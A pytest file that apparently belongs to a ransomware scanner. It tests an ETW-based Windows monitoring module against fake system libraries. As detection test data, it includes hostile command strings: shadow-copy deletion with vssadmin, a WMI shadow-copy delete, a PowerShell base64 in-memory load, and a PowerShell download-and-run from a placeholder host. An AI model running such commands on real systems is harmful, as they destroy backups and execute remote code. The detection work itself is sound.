"""The Windows ETW source (core/runtime_etw.py) with fake Windows libraries.

tests/test_runtime_etw.py opens a real ETW session on Windows. These tests run
on every platform: they replace advapi32, kernel32, ntdll, tdh and shell32 with
small fakes that answer like the real calls, so the session's error handling,
the property reader, the record dispatch and the event batches are checked on
the Linux coverage job too. Nothing here calls the Windows API, starts a
process or touches shadow copies; the "commands" are plain strings."""

import ctypes
import logging
import os
import queue
import threading
import time

import pytest

from core import runtime_etw as E
from core import vss_guard


class Fn:
    """A fake DLL export: records its calls, returns the next queued result.
    `effect` runs with the call's arguments first (to fill out-parameters)."""

    def __init__(self, *results, effect=None):
        self.results = list(results) or [0]
        self.effect = effect
        self.calls = []

    def __call__(self, *args):
        self.calls.append(args)
        if self.effect is not None:
            self.effect(*args)
        return self.results.pop(0) if len(self.results) > 1 else self.results[0]


class Lib:
    def __init__(self, **fns):
        self.__dict__.update(fns)


def _use(monkeypatch, **libs):
    def fake_dll(name):
        if name not in libs:
            raise OSError(f"no fake {name}")
        return libs[name]
    monkeypatch.setattr(E, "_dll", fake_dll)


def _out(ref):
    """The ctypes object behind a byref() argument."""
    return ref._obj


# ------------------------------------------------------------------ helpers
def test_dll_and_last_error_off_windows(monkeypatch):
    monkeypatch.setattr(ctypes, "WinDLL", lambda name, use_last_error: (name, use_last_error),
                        raising=False)
    assert E._dll("advapi32") == ("advapi32", True)      # last-error capture is on
    monkeypatch.delattr(ctypes, "WinDLL")
    with pytest.raises(OSError, match="Windows only"):
        E._dll("advapi32")
    monkeypatch.delattr(ctypes, "get_last_error", raising=False)
    assert E._last_error() == 0


def test_guid_bytes_are_the_windows_layout():
    u = E.KERNEL_FILE
    assert bytes(E.GUID.of(u)) == u.bytes_le


def test_is_admin_asks_shell32_on_windows(monkeypatch):
    monkeypatch.setattr(E.sys, "platform", "win32")
    _use(monkeypatch, shell32=Lib(IsUserAnAdmin=Fn(1)))
    assert E.is_admin() is True
    _use(monkeypatch, shell32=Lib(IsUserAnAdmin=Fn(0)))
    assert E.is_admin() is False
    _use(monkeypatch)                                   # shell32 missing: not admin
    assert E.is_admin() is False
    monkeypatch.setattr(E.sys, "platform", "linux")
    assert E.is_admin() is False


def test_device_map_reads_every_drive_letter_on_windows(monkeypatch):
    targets = {"C:": "\\Device\\HarddiskVolume3\\", "E:": "\\Device\\CdRom0"}

    def query(drive, buf, size):
        buf.value = targets.get(drive, "")
        return len(buf.value)

    monkeypatch.setattr(E.sys, "platform", "win32")
    lib = Lib(QueryDosDeviceW=lambda d, b, n: query(d, b, n))
    _use(monkeypatch, kernel32=lib)
    assert E.device_map() == {"\\device\\harddiskvolume3": "C:", "\\device\\cdrom0": "E:"}
    monkeypatch.setattr(E.sys, "platform", "linux")
    assert E.device_map() == {}


def test_dos_path_keeps_a_win32_namespace_path():
    assert E.dos_path("\\??\\C:\\x\\a.docx", {}) == "C:\\x\\a.docx"
    assert E.dos_path("\\Device\\Vol", {"\\device\\vol": "D:"}) == "D:"


def _cmdline_libs(cmd, *, handle=0x44, size=None, second_rc=0, null_buffer=False):
    """kernel32/ntdll fakes that answer NtQueryInformationProcess(60) with `cmd`."""
    text = ctypes.create_unicode_buffer(cmd)
    us = E.UNICODE_STRING(2 * len(cmd), 2 * len(cmd) + 2,
                          None if null_buffer else ctypes.addressof(text))
    need = ctypes.sizeof(us) if size is None else size
    calls = []

    def query(h, cls, buf, length, size_ref):
        calls.append((h, cls, length))
        _out(size_ref).value = need
        if buf is None:
            return 0xC0000004                    # STATUS_INFO_LENGTH_MISMATCH
        ctypes.memmove(buf, ctypes.byref(us), ctypes.sizeof(us))
        return second_rc

    close = Fn(1)
    k32 = Lib(OpenProcess=Fn(handle), CloseHandle=close)
    nt = Lib(NtQueryInformationProcess=query)
    return {"kernel32": k32, "ntdll": nt}, calls, close, text


def test_command_line_reads_the_process_parameters(monkeypatch):
    monkeypatch.setattr(E.sys, "platform", "win32")
    libs, calls, close, _keep = _cmdline_libs("vssadmin delete shadows /all")
    _use(monkeypatch, **libs)
    assert E.command_line(1234) == "vssadmin delete shadows /all"
    assert libs["kernel32"].OpenProcess.calls == [(0x1000, 0, 1234)]
    assert [c[1] for c in calls] == [60, 60]             # ProcessCommandLineInformation
    assert close.calls == [(0x44,)]                      # the handle is always closed


@pytest.mark.parametrize("kw", [{"handle": 0}, {"size": 0}, {"size": (1 << 20) + 1},
                                {"second_rc": 0xC0000022}, {"null_buffer": True}])
def test_command_line_is_empty_when_the_process_cannot_be_read(monkeypatch, kw):
    monkeypatch.setattr(E.sys, "platform", "win32")
    libs, _calls, close, _keep = _cmdline_libs("x.exe", **kw)
    _use(monkeypatch, **libs)
    assert E.command_line(1234) == ""
    assert close.calls == ([] if kw == {"handle": 0} else [(0x44,)])


def test_command_line_is_empty_off_windows(monkeypatch):
    monkeypatch.setattr(E.sys, "platform", "linux")
    assert E.command_line(1) == ""


def test_alive_uses_the_process_table(monkeypatch):
    import core.containment as C
    monkeypatch.setattr(C, "process_table", lambda: {77: (1, "a.exe")})
    assert E._alive(77) and not E._alive(78)

    def broken():
        raise OSError("no table")
    monkeypatch.setattr(C, "process_table", broken)
    assert E._alive(77) is False


# ------------------------------------------------------------------ bookkeeping on any OS
def _ns(path):
    return "\\??\\" + path                    # a kernel name dos_path maps on every OS


def test_writes_from_this_process_and_system_are_ignored(tmp_path):
    root = str(tmp_path)
    a = os.path.join(root, "a.docx")
    w = E.FileWrites([root], {}, settle=0.5, own_pid=1)
    for pid in (1, 4, 0):
        w.feed(E.EV_CREATE, pid, 0xA0 + pid, _ns(a), 0.0)
        w.feed(E.EV_WRITE, pid, 0xA0 + pid, "", 0.1)
        w.feed(E.EV_CLEANUP, pid, 0xA0 + pid, "", 0.2)
    assert w.ready(10.0) == []


def test_a_write_with_no_cleanup_counts_after_the_settle_time(tmp_path):
    root = str(tmp_path)
    a = os.path.join(root, "a.docx")
    w = E.FileWrites([root], {}, settle=0.5, own_pid=1)
    w.feed(E.EV_CREATE, 500, 0xA0, _ns(a), 0.0)
    w.feed(E.EV_WRITE, 500, 0xA0, "", 0.1)
    w.feed(E.EV_WRITE, 500, 0xA0, "", 0.4)                # a later write restarts the wait
    assert w.ready(0.8) == []
    assert w.ready(0.9) == [(500, a)]
    assert w.ready(5.0) == []                              # reported once


def test_files_outside_the_roots_and_reused_file_objects_are_dropped(tmp_path):
    root = tmp_path / "root"
    root.mkdir()
    inside, outside = str(root / "a.docx"), str(tmp_path / "b.docx")
    w = E.FileWrites([str(root)], {}, settle=0.5, own_pid=1)
    w.feed(E.EV_CREATE, 500, 0xA0, _ns(outside), 0.0)
    w.feed(E.EV_WRITE, 500, 0xA0, "", 0.1)
    w.feed(E.EV_CREATE, 500, 0xB0, _ns(inside), 0.0)
    w.feed(E.EV_CREATE, 500, 0xB0, _ns(outside), 0.0)     # the object now names another file
    w.feed(E.EV_WRITE, 500, 0xB0, "", 0.1)
    w.feed(E.EV_CREATE, 500, 0xC0, "", 0.0)               # no name at all
    assert w.ready(10.0) == []


def test_the_name_map_drops_its_oldest_half_when_full(tmp_path, monkeypatch):
    monkeypatch.setattr(E, "MAX_OPEN_OBJECTS", 4)
    root = str(tmp_path)
    w = E.FileWrites([root], {}, settle=0.5, own_pid=1)
    for fo in range(4):
        w.feed(E.EV_CREATE, 500, fo, _ns(os.path.join(root, f"{fo}.docx")), 0.0, 100.0)
    assert len(w._names) == 4 and len(w._opened) == 4
    w.feed(E.EV_CREATE, 500, 9, _ns(os.path.join(root, "9.docx")), 0.0, 100.0)
    assert sorted(w._names) == [2, 3, 9]
    assert sorted(fo for _pid, fo in w._opened) == [2, 3, 9]
    w.feed(E.EV_WRITE, 500, 0, "", 0.1)                   # forgotten: no longer counted
    w.feed(E.EV_WRITE, 500, 3, "", 0.1)
    w.feed(E.EV_CLEANUP, 500, 3, "", 0.2)
    assert w.ready(0.2) == [(500, os.path.join(root, "3.docx"))]


def test_a_cached_write_needs_the_file_time_inside_the_open_window(tmp_path):
    root = str(tmp_path)
    late, gone = os.path.join(root, "late.docx"), os.path.join(root, "gone.docx")
    times = {late: 100.9}                                 # changed after the handle closed
    w = E.FileWrites([root], {}, settle=0.5, own_pid=1, mtime=times.get)
    w.feed(E.EV_CREATE, 500, 0xA0, _ns(late), 0.0, 100.0)
    w.feed(E.EV_CLEANUP, 500, 0xA0, "", 0.1, 100.2)
    w.feed(E.EV_CREATE, 500, 0xB0, _ns(gone), 0.0, 100.0)
    w.feed(E.EV_CLEANUP, 500, 0xB0, "", 0.1, 100.2)       # no file time: deleted
    assert w.ready(0.2) == []
    assert E._mtime(str(tmp_path / "missing")) is None


# ------------------------------------------------------------------ the session
def _advapi(start=(0,), enable=(0,), control=(0,), **more):
    return Lib(StartTraceW=Fn(*start), ControlTraceW=Fn(*control),
               EnableTraceEx2=Fn(*enable), CloseTrace=Fn(0), **more)


def test_properties_ask_for_a_fast_real_time_session():
    s = E.EtwSession(flush_ms=1)
    assert s.flush_ms == 10                                # never below 10 ms
    buf = s._properties()
    p = E.EVENT_TRACE_PROPERTIES.from_buffer(buf)
    assert p.Wnode.BufferSize == len(buf)
    assert p.LogFileMode == E.EVENT_TRACE_REAL_TIME_MODE | E.EVENT_TRACE_USE_MS_FLUSH_TIMER
    assert p.FlushTimer == 10 and p.Wnode.ClientContext == 2
    assert p.LoggerNameOffset == ctypes.sizeof(E.EVENT_TRACE_PROPERTIES)
    assert len(buf) >= p.LoggerNameOffset + 2 * (len(s.name) + 1)


def test_start_enables_every_provider(monkeypatch):
    adv = _advapi()
    _use(monkeypatch, advapi32=adv)
    s = E.EtwSession()
    providers = [(E.KERNEL_FILE, E.FILE_KEYWORDS), (E.KERNEL_PROCESS, E.KW_PROCESS)]
    assert s.start(providers) and s.error == ""
    assert len(adv.StartTraceW.calls) == 1 and adv.ControlTraceW.calls == []
    enabled = [(bytes(_out(c[1])), c[4]) for c in adv.EnableTraceEx2.calls]
    assert enabled == [(E.KERNEL_FILE.bytes_le, E.FILE_KEYWORDS),
                       (E.KERNEL_PROCESS.bytes_le, E.KW_PROCESS)]
    assert all(c[2] == E.EVENT_CONTROL_CODE_ENABLE_PROVIDER and c[3] == E.TRACE_LEVEL_VERBOSE
               for c in adv.EnableTraceEx2.calls)


def test_start_replaces_a_session_left_by_a_crash(monkeypatch):
    adv = _advapi(start=(E.ERROR_ALREADY_EXISTS, 0))
    _use(monkeypatch, advapi32=adv)
    s = E.EtwSession()
    assert s.start([(E.KERNEL_FILE, E.FILE_KEYWORDS)])
    assert len(adv.StartTraceW.calls) == 2
    (stop,) = adv.ControlTraceW.calls
    assert stop[1] == s.name and stop[3] == E.EVENT_TRACE_CONTROL_STOP


@pytest.mark.parametrize("rc, error", [(E.ERROR_ACCESS_DENIED, "ETW needs administrator rights"),
                                       (87, "StartTrace failed (87)")])
def test_start_reports_why_the_session_did_not_open(monkeypatch, rc, error):
    adv = _advapi(start=(rc,))
    _use(monkeypatch, advapi32=adv)
    s = E.EtwSession()
    assert not s.start([(E.KERNEL_FILE, E.FILE_KEYWORDS)])
    assert s.error == error and adv.EnableTraceEx2.calls == []


def test_start_stops_the_session_when_a_provider_fails(monkeypatch):
    adv = _advapi(enable=(0, 5))
    _use(monkeypatch, advapi32=adv)
    monkeypatch.setattr(E.sys, "platform", "win32")
    s = E.EtwSession()
    ok = s.start([(E.KERNEL_FILE, E.FILE_KEYWORDS), (E.KERNEL_PROCESS, E.KW_PROCESS)])
    assert not ok
    assert s.error == f"EnableTraceEx2 failed for {E.KERNEL_PROCESS} (5)"
    assert adv.ControlTraceW.calls[-1][3] == E.EVENT_TRACE_CONTROL_STOP   # stopped again
    assert s._props_buf is None


def test_run_delivers_records_to_the_callback(monkeypatch):
    seen = []

    def process(trace_ref, count, start, end):
        lf = process.logfile
        rec = E.EVENT_RECORD()
        rec.EventHeader.EventDescriptor.Id = E.EV_WRITE
        rec.EventHeader.ProcessId = 321
        lf.EventRecordCallback(ctypes.pointer(rec))
        return E.ERROR_CANCELLED                            # stop() ends ProcessTrace so

    def open_trace(ref):
        lf = _out(ref)
        assert lf.LoggerName == E.SESSION_NAME
        assert lf.ProcessTraceMode & E.PROCESS_TRACE_MODE_EVENT_RECORD
        process.logfile = lf
        return 0x1234

    _use(monkeypatch, advapi32=Lib(OpenTraceW=open_trace, ProcessTrace=process))
    s = E.EtwSession()
    s.run(lambda rec: seen.append((rec.contents.EventHeader.EventDescriptor.Id,
                                   rec.contents.EventHeader.ProcessId)))
    assert seen == [(E.EV_WRITE, 321)]
    assert s.trace.value == 0x1234 and s.error == ""


def test_run_reports_a_failed_open_or_an_early_end(monkeypatch):
    _use(monkeypatch, advapi32=Lib(OpenTraceW=lambda ref: E.INVALID_PROCESSTRACE_HANDLE,
                                   ProcessTrace=Fn(0)))
    monkeypatch.setattr(E, "_last_error", lambda: 5)
    s = E.EtwSession()
    s.run(lambda rec: None)
    assert s.error == "OpenTrace failed (5)"
    _use(monkeypatch, advapi32=Lib(OpenTraceW=lambda ref: 7, ProcessTrace=Fn(1450)))
    s = E.EtwSession()
    s.run(lambda rec: None)
    assert s.error == "ProcessTrace ended (1450)"


def test_events_lost_reads_the_session_counters(monkeypatch):
    s = E.EtwSession()
    assert s.events_lost() == 0                             # not started

    def query(handle, name, buf, code):
        E.EVENT_TRACE_PROPERTIES.from_buffer(buf).EventsLost = 17
        return 0

    s._props_buf = s._properties()
    _use(monkeypatch, advapi32=Lib(ControlTraceW=query))
    assert s.events_lost() == 17
    _use(monkeypatch, advapi32=Lib(ControlTraceW=Fn(6)))
    assert s.events_lost() == 0                             # the query failed


def test_stop_closes_the_trace_and_the_session_once(monkeypatch):
    adv = _advapi()
    _use(monkeypatch, advapi32=adv)
    monkeypatch.setattr(E.sys, "platform", "win32")
    s = E.EtwSession()
    s.trace = ctypes.c_uint64(0x1234)
    s._props_buf = s._properties()
    s.stop()
    assert len(adv.CloseTrace.calls) == 1
    assert [c[3] for c in adv.ControlTraceW.calls] == [E.EVENT_TRACE_CONTROL_STOP]
    assert s.trace.value == E.INVALID_PROCESSTRACE_HANDLE and s._props_buf is None
    s.stop()
    assert len(adv.CloseTrace.calls) == 1 and len(adv.ControlTraceW.calls) == 1
    monkeypatch.setattr(E.sys, "platform", "linux")
    E.EtwSession().stop()                                   # nothing to do off Windows


# ------------------------------------------------------------------ the property reader
def _tdh(values, size_rc=0, get_rc=0):
    """A tdh fake: property name -> raw bytes."""
    def name_of(desc_ref):
        return ctypes.wstring_at(_out(desc_ref).PropertyName)

    def get_size(record, n, info, count, desc_ref, size_ref):
        data = values.get(name_of(desc_ref), b"")
        _out(size_ref).value = len(data)
        return size_rc

    def get(record, n, info, count, desc_ref, size, buf):
        data = values[name_of(desc_ref)]
        ctypes.memmove(buf, data, min(size, len(data)))
        return get_rc

    return Lib(TdhGetPropertySize=get_size, TdhGetProperty=get)


def test_tdh_reader_reads_numbers_and_text(monkeypatch):
    values = {"ProcessID": (4242).to_bytes(4, "little"),
              "FileName": "\\Device\\Vol\\a.docx".encode("utf-16-le") + b"\x00\x00junk",
              "Empty": b""}
    _use(monkeypatch, tdh=_tdh(values))
    r = E.TdhReader()
    rec = ctypes.pointer(E.EVENT_RECORD())
    assert r.number(rec, "ProcessID") == 4242
    assert r.text(rec, "FileName") == "\\Device\\Vol\\a.docx"   # cut at the first NUL
    assert r.raw(rec, "Empty") is None and r.number(rec, "Empty") is None
    assert r.text(rec, "Missing") == ""
    assert set(r._names) == {"ProcessID", "FileName", "Empty", "Missing"}   # names kept


@pytest.mark.parametrize("rc", [{"size_rc": 1168}, {"get_rc": 122}])
def test_tdh_reader_returns_nothing_when_tdh_fails(monkeypatch, rc):
    _use(monkeypatch, tdh=_tdh({"ProcessID": b"\x01\x00\x00\x00"}, **rc))
    r = E.TdhReader()
    assert r.raw(ctypes.pointer(E.EVENT_RECORD()), "ProcessID") is None


# ------------------------------------------------------------------ record dispatch
class FakeTdh:
    def __init__(self, **props):
        self.props = props

    def number(self, rec, name):
        v = self.props.get(name)
        return v if isinstance(v, int) else None

    def text(self, rec, name):
        v = self.props.get(name)
        return v if isinstance(v, str) else ""


def _source(tmp_path, **props):
    src = E.EtwSource([str(tmp_path)])
    src._tdh = FakeTdh(**props)
    src._proc_guid = bytes(E.GUID.of(E.KERNEL_PROCESS))
    src._wmi_guid = bytes(E.GUID.of(vss_guard.WMI_ACTIVITY))
    return src


def _record(provider, eid, pid=0, timestamp=0):
    rec = E.EVENT_RECORD()
    rec.EventHeader.ProviderId = E.GUID.of(provider)
    rec.EventHeader.EventDescriptor.Id = eid
    rec.EventHeader.ProcessId = pid
    rec.EventHeader.TimeStamp = timestamp
    return ctypes.pointer(rec)


def _queued(src):
    out = []
    while not src._raw.empty():
        eid, pid, fo, name, _ts, wall = src._raw.get_nowait()
        out.append((eid, pid, fo, name, wall))
    return out


@pytest.mark.parametrize("cmd, expect", [
    ("vssadmin.exe delete shadows /all /quiet",
     (E.EV_INHIBIT, 900, 0, "vssadmin.exe delete shadows /all /quiet", 0.0)),
    ("powershell.exe -c [Reflection.Assembly]::Load([Convert]::FromBase64String('AAAA'))",
     (E.EV_FILELESS, 900, 0, "PowerShell loads and runs code in memory: powershell.exe -c "
      "[Reflection.Assembly]::Load([Convert]::FromBase64String('AAAA'))", 1.0)),
    ("powershell.exe -c iex (New-Object Net.WebClient).DownloadString('http://example.invalid/a')",
     (E.EV_FILELESS, 900, 0, "PowerShell downloads and runs script: powershell.exe -c iex "
      "(New-Object Net.WebClient).DownloadString('http://example.invalid/a')", 0.5)),
    ("notepad.exe a.txt", None),
])
def test_a_process_start_is_judged_by_its_command_line(tmp_path, monkeypatch, cmd, expect):
    monkeypatch.setattr(E, "command_line", lambda pid: cmd if pid == 900 else "")
    src = _source(tmp_path, ProcessID=900)
    src._on_record(_record(E.KERNEL_PROCESS, E.EV_PROCESS_START))
    assert _queued(src) == ([expect] if expect else [])
    assert src.lost == 0 and src.seen == {}


def test_a_process_start_without_a_pid_is_not_looked_up(tmp_path, monkeypatch):
    looked = []
    monkeypatch.setattr(E, "command_line", lambda pid: looked.append(pid) or "x")
    src = _source(tmp_path)
    src._on_record(_record(E.KERNEL_PROCESS, E.EV_PROCESS_START))
    assert looked == [] and _queued(src) == []


@pytest.mark.parametrize("image, queued", [("\\Windows\\System32\\VSSAPI.DLL", True),
                                           ("\\Windows\\System32\\kernel32.dll", False)])
def test_a_vssapi_load_is_queued(tmp_path, image, queued):
    src = _source(tmp_path, ImageName=image, ProcessID=901)
    src._on_record(_record(E.KERNEL_PROCESS, vss_guard.EV_IMAGE_LOAD))
    assert _queued(src) == ([(E.EV_VSSAPI, 901, 0, "", 0.0)] if queued else [])


DELETE_OP = ("  Start IWbemServices::DeleteInstance - root\\cimv2 : "
             "Win32_ShadowCopy.ID='{0}'  ")


@pytest.mark.parametrize("local, pid", [(1, 902), (0, 0)])
def test_a_wmi_shadow_deletion_names_a_local_client_only(tmp_path, local, pid):
    src = _source(tmp_path, Operation=DELETE_OP, ClientProcessId=902, IsLocal=local)
    src._on_record(_record(vss_guard.WMI_ACTIVITY, vss_guard.EV_WMI_OPERATION_START))
    assert _queued(src) == [(E.EV_WMI_DELETE, pid, 0, DELETE_OP.strip(), 0.0)]


def test_other_wmi_operations_are_ignored(tmp_path):
    src = _source(tmp_path, Operation="Start IWbemServices::ExecQuery - select * from "
                                      "Win32_Process", ClientProcessId=902, IsLocal=1)
    src._on_record(_record(vss_guard.WMI_ACTIVITY, vss_guard.EV_WMI_OPERATION_START))
    src._on_record(_record(vss_guard.WMI_ACTIVITY, 99))
    assert _queued(src) == []


def test_file_records_are_queued_with_their_event_time(tmp_path):
    src = _source(tmp_path, FileObject=0xA0, FileName="\\Device\\Vol\\a.docx")
    stamp = int((E.FILETIME_UNIX_OFFSET + 1000) * 10_000_000)
    src._on_record(_record(E.KERNEL_FILE, E.EV_CREATE, pid=500, timestamp=stamp))
    src._on_record(_record(E.KERNEL_FILE, E.EV_WRITE, pid=500, timestamp=stamp))
    src._on_record(_record(E.KERNEL_FILE, 99, pid=500))                  # not a file event
    assert _queued(src) == [(E.EV_CREATE, 500, 0xA0, "\\Device\\Vol\\a.docx", 1000.0),
                            (E.EV_WRITE, 500, 0xA0, "", 1000.0)]
    assert src.seen == {E.EV_CREATE: 1, E.EV_WRITE: 1}


@pytest.mark.parametrize("info, queued", [(20, True), (10, True), (4, False), (None, False)])
def test_only_information_changes_that_modify_a_file_are_queued(tmp_path, info, queued):
    props = {"FileObject": 0xA0}
    if info is not None:
        props["InfoClass"] = info
    src = _source(tmp_path, **props)
    src._on_record(_record(E.KERNEL_FILE, E.EV_SET_INFORMATION, pid=500))
    assert len(_queued(src)) == (1 if queued else 0)
    assert src.seen == {E.EV_SET_INFORMATION: 1}


def test_a_full_queue_or_a_bad_record_counts_as_lost(tmp_path):
    src = _source(tmp_path, FileObject=0xA0)
    src._raw = queue.Queue(1)
    src._on_record(_record(E.KERNEL_FILE, E.EV_WRITE, pid=500))
    src._on_record(_record(E.KERNEL_FILE, E.EV_WRITE, pid=500))          # queue is full
    assert src.lost == 1

    class Broken:
        @property
        def contents(self):
            raise ValueError("bad pointer")
    src._on_record(Broken())                                             # never raises
    assert src.lost == 2


# ------------------------------------------------------------------ batches
@pytest.fixture
def table(monkeypatch):
    import core.containment as C
    procs = {700: (1, "bad.exe"), 701: (1, "ps.exe"), 702: (1, "w.exe")}
    monkeypatch.setattr(C, "process_table", lambda: procs)
    return procs


def _ready_source(tmp_path, monkeypatch):
    src = E.EtwSource([str(tmp_path)], interval=0.02)
    monkeypatch.setattr(src, "available", lambda: True)
    monkeypatch.setattr(E, "device_map", lambda query=None: {})
    src._session = object()                      # started: events() opens nothing
    src.watch_processes = False
    return src


def test_events_turn_raw_records_into_batches(tmp_path, monkeypatch, caplog, table):
    secret = tmp_path / "locked.docx"
    secret.write_bytes(os.urandom(65536))
    plain = tmp_path / "notes.txt"
    plain.write_bytes(b"meeting notes, nothing to see here\n" * 200)
    src = _ready_source(tmp_path, monkeypatch)
    now = time.monotonic()
    for item in [(E.EV_INHIBIT, 700, 0, "vssadmin delete shadows /all", now, 0.0),
                 (E.EV_VSSAPI, 700, 0, "", now, 0.0),
                 (E.EV_WMI_DELETE, 700, 0, "Win32_ShadowCopy delete", now, 0.0),
                 (E.EV_WMI_DELETE, 0, 0, "Win32_ShadowCopy remote", now, 0.0),
                 (E.EV_FILELESS, 701, 0, "PowerShell in memory", now, 1.0),
                 (E.EV_FILELESS, 701, 0, "PowerShell downloads", now, 0.5),
                 (E.EV_CREATE, 702, 0xA0, _ns(str(secret)), now, 0.0),
                 (E.EV_WRITE, 702, 0xA0, "", now, 0.0),
                 (E.EV_CREATE, 702, 0xA1, _ns(str(secret)), now, 0.0),   # a second handle
                 (E.EV_WRITE, 702, 0xA1, "", now, 0.0),
                 (E.EV_CREATE, 702, 0xB0, _ns(str(plain)), now, 0.0),
                 (E.EV_WRITE, 702, 0xB0, "", now, 0.0),
                 (E.EV_CLEANUP, 702, 0xA0, "", now, 0.0),
                 (E.EV_CLEANUP, 702, 0xA1, "", now, 0.0),
                 (E.EV_CLEANUP, 702, 0xB0, "", now, 0.0)]:
        src._raw.put_nowait(item)
    stop = threading.Event()
    with caplog.at_level(logging.CRITICAL, logger="RansomwareScanner.runtime"):
        batch = next(iter(src.events(stop)))
    stop.set()
    got = [(e.kind, e.pid, e.path, e.process, e.severity, e.encrypted) for e in batch]
    assert got == [
        ("inhibit", 700, "vssadmin delete shadows /all", "bad.exe", "", None),
        ("inhibit", 700, "WMI: Win32_ShadowCopy delete", "bad.exe", "", None),
        ("memory", 701, "PowerShell in memory", "ps.exe", "high", None),
        ("memory", 701, "PowerShell downloads", "ps.exe", "medium", None),
        ("write", 702, str(secret), "w.exe", "", True),               # one event per file
        ("write", 702, str(plain), "w.exe", "", False),
    ]
    assert 700 in src.api_watch.loaded
    assert "another machine or an unknown process" in caplog.text


def test_events_yield_nothing_when_etw_is_unavailable(tmp_path, caplog, monkeypatch):
    # Off Windows even on a Windows runner: there, as administrator, a real
    # session would start and events() would wait for a stop that never comes.
    monkeypatch.setattr(E.sys, "platform", "linux")
    src = E.EtwSource([str(tmp_path)])
    with caplog.at_level(logging.WARNING, logger="RansomwareScanner.runtime"):
        assert list(src.events(threading.Event())) == []
    assert "ETW unavailable (ETW is Windows only)" in caplog.text


def test_events_yield_nothing_when_the_session_does_not_start(tmp_path, monkeypatch):
    src = E.EtwSource([str(tmp_path)])
    monkeypatch.setattr(src, "available", lambda: True)
    monkeypatch.setattr(src, "_start", lambda: False)
    assert list(src.events(threading.Event())) == []


def test_availability_needs_a_folder_and_administrator_rights(tmp_path, monkeypatch):
    monkeypatch.setattr(E.sys, "platform", "win32")
    assert not E.EtwSource([str(tmp_path / "missing")]).available()
    src = E.EtwSource([str(tmp_path / "missing")])
    src.available()
    assert src.error == "no folder to protect"
    monkeypatch.setattr(E, "is_admin", lambda: False)
    src = E.EtwSource([str(tmp_path)])
    assert not src.available() and src.error == "ETW needs administrator rights"
    monkeypatch.setattr(E, "is_admin", lambda: True)
    assert E.EtwSource([str(tmp_path)]).available()


def test_a_drop_in_shadow_copies_stops_the_process_that_loaded_vssapi(tmp_path, monkeypatch,
                                                                       table):
    counts = iter([3, 1])
    src = E.EtwSource([str(tmp_path)])
    src.count_shadows = lambda: next(counts)
    monkeypatch.setattr(E, "_alive", lambda pid: True)
    src.api_watch.load(700, time.monotonic())
    assert src._api_deletions() == []                        # first count: nothing to compare
    assert src._api_deletions() == []                        # asked again within a second
    src._next_count = 0.0
    (hit,) = src._api_deletions()
    assert (hit.kind, hit.pid, hit.process) == ("inhibit", 700, "bad.exe")
    assert hit.path == "VSS API: shadow copies 3 -> 1 after it loaded vssapi.dll"


def test_a_failed_shadow_count_and_a_switched_off_watch_find_nothing(tmp_path):
    src = E.EtwSource([str(tmp_path)])

    def broken():
        raise OSError("no access")
    src.count_shadows = broken
    assert src._api_deletions() == []
    src.watch_processes = False
    src._next_count = 0.0
    assert src._api_deletions() == []


def test_process_names_are_cached_and_survive_a_broken_table(tmp_path, monkeypatch, table):
    import core.containment as C
    src = E.EtwSource([str(tmp_path)])
    assert src._name_of(700) == "bad.exe" and src._name_of(9) == ""
    table[700] = (1, "renamed.exe")
    assert src._name_of(700) == "bad.exe"                    # cached

    def broken():
        raise OSError("no table")
    monkeypatch.setattr(C, "process_table", broken)
    assert src._name_of(55) == ""


class FakeSession:
    instances: list["FakeSession"] = []

    def __init__(self, ok=True):
        self.ok, self.error, self.providers, self.stopped = ok, "", None, False
        self.ran = threading.Event()
        FakeSession.instances.append(self)

    def start(self, providers):
        self.providers = list(providers)
        if not self.ok:
            self.error = "StartTrace failed (87)"
        return self.ok

    def run(self, on_record):
        self.ran.set()

    def stop(self):
        self.stopped = True


@pytest.mark.parametrize("watch", [True, False])
def test_start_opens_the_session_with_the_right_providers(tmp_path, monkeypatch, watch):
    FakeSession.instances = []
    monkeypatch.setattr(E, "TdhReader", lambda: FakeTdh())
    monkeypatch.setattr(E, "EtwSession", FakeSession)
    monkeypatch.setattr(E.time, "sleep", lambda s: None)
    src = E.EtwSource([str(tmp_path)], watch_processes=watch)
    assert src._start()
    (session,) = FakeSession.instances
    assert session.ran.wait(5)
    expected = [(E.KERNEL_FILE, E.FILE_KEYWORDS)]
    if watch:
        expected += [(E.KERNEL_PROCESS, E.KW_PROCESS | vss_guard.KW_IMAGE),
                     *vss_guard.providers()]
    assert session.providers == expected
    assert src._proc_guid == E.KERNEL_PROCESS.bytes_le
    src.close()
    assert session.stopped and src._session is None and src._thread is None
    src.close()                                              # twice is harmless


def test_start_keeps_the_session_error(tmp_path, monkeypatch):
    monkeypatch.setattr(E, "TdhReader", lambda: FakeTdh())
    monkeypatch.setattr(E, "EtwSession", lambda: FakeSession(ok=False))
    src = E.EtwSource([str(tmp_path)])
    assert not src._start()
    assert src.error == "StartTrace failed (87)" and src._session is None
